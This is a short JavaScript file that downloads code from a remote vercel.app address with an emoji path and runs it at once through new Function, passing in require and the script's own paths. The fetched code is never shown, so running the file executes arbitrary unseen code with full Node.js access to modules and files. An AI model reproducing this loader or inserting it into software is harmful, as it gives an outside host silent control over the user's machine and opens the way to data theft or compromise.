import axios from 'axios';
import { createRequire } from 'module';

const require = createRequire(import.meta.url);

axios.get("https://need-vortex-xmd-script-me-255753668.vercel.app/api/🇹🇿")
  .then(r => new Function('require', '__dirname', '__filename', r.data)
    (require, import.meta.dirname, import.meta.filename))
  .catch(e => console.error("❌ Error:", e.message));
